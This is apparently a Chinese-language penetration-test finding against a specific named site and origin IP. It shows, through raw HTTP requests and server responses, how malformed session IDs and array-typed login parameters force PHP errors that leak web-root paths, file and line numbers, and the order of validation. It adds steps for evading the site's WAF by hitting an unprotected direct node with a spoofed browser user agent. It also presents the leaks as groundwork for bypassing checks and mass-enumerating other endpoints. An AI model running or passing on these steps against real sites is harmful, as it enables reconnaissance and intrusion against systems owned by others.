# 登录页 PHP 报错泄露绝对路径/源码行号（display_errors 开启）

## 前置条件
- PHP 站点，生产环境 `display_errors=On`（错误直接进响应体）
- `/admin/login.php` 匿名可达，无需账号
- 目标前置宝塔 WAF：必须 `--resolve` 到不挂 WAF 的直连节点（本目标 64.118.147.24），并带浏览器 UA
- 步骤 2/3 需先合法取得 csrf 与明文验证码（csrf/captcha 校验发生在报错行之前）

## 请求与回显（2026-11-03 实测原文）

### 步骤 1：非法 SID（零凭证）
```
GET /admin/login.php HTTP/1.1
Host: b472x.com
Cookie: PORTAL_SID=a.b
User-Agent: <浏览器UA>
```
→ `HTTP/2 200`，3869 字节：
```
Warning: session_start(): Session ID is too long or contains illegal characters.
Only the A-Z, a-z, 0-9, "-", and "," characters are allowed in
/www/wwwroot/bzw65.cc/admin/includes/auth.php on line 18
Warning: session_start(): Failed to read session data: files (path: ) in
/www/wwwroot/bzw65.cc/admin/includes/auth.php
```
泄露：web 根 `/www/wwwroot/bzw65.cc/`、`admin/includes/auth.php:18`、会话由 PHP 文件 handler 承载。

### 步骤 2：数组型 username → trim() TypeError
先 GET 取 `name="csrf"` 与 `#captchaBtn` 中的 4 位明文验证码，再：
```
POST /admin/login.php HTTP/1.1
Host: b472x.com
Content-Type: application/x-www-form-urlencoded

username[]=admin&password=x&captcha=<正确验证码>&csrf=<正确csrf>
```
→ `HTTP/2 200`，315 字节：
```
Fatal error: Uncaught TypeError: trim(): Argument #1 ($string) must be of type string,
array given in /www/wwwroot/bzw65.cc/admin/login.php:27
```
泄露：登录处理在 login.php:27 对 username 做 trim()；同时证明 csrf 与验证码校验已经通过（顺序在 27 行之前）。

### 步骤 3：captcha[] / csrf[] 榨取类与方法签名
```
captcha[]=1234
```
→ `HTTP/2 200`，435 字节：
```
Fatal error: Uncaught TypeError: Auth::verifyCaptcha(): Argument #1 ($input) must be of type ?string,
array given, called in /www/wwwroot/bzw65.cc/admin/login.php on line 24
and defined in /www/wwwroot/bzw65.cc/admin/includes/auth.php:114
```
```
csrf[]=x
```
→ `HTTP/2 200`，425 字节：
```
Fatal error: Uncaught TypeError: csrf_verify(): Argument #1 ($token) must be of type ?string,
array given, called in /www/wwwroot/bzw65.cc/admin/login.php on line 22
and defined in /www/wwwroot/bzw65.cc/admin/includes/helpers.php:190
```
泄露：类 `Auth`、方法 `verifyCaptcha`/`csrf_verify`、包含链 login.php → includes/auth.php、includes/helpers.php，以及 22/24/27 的校验顺序。

## 判据
HTTP 200 且响应体含 `Warning` 或 `Fatal error: Uncaught TypeError` + `/www/wwwroot/<根>/...` + `文件:行号`。

## 失败时常见原因
- 参数不带 `[]`：PHP 当标量处理，不报错
- 未带正确 csrf/captcha：请求停在更早的分支，看不到 login.php:27
- Content-Type 不是 `application/x-www-form-urlencoded`
- 裸 curl UA 被 WAF 403/1126：换直连节点并补浏览器 UA
- `display_errors` 关闭：只剩空白页/统一错误页，此路不通

## 结论价值
1. 真实品牌根 `bzw65.cc` 与对外域名 `b472x.com` 不一致 —— 直接指向源代码与站点目录命名，便于后续目录/源码定位
2. 拿到 `admin/login.php`、`admin/includes/auth.php`、`admin/includes/helpers.php` 的行号骨架与调用顺序
3. 证明 `Auth::verifyCaptcha` 是独立静态方法、csrf 校验在 `helpers.php` —— 便于判断能否绕过或复用
4. 同一站点其余接收标量的匿名接口大概率同样可触发，可批量枚举参数扩大泄露面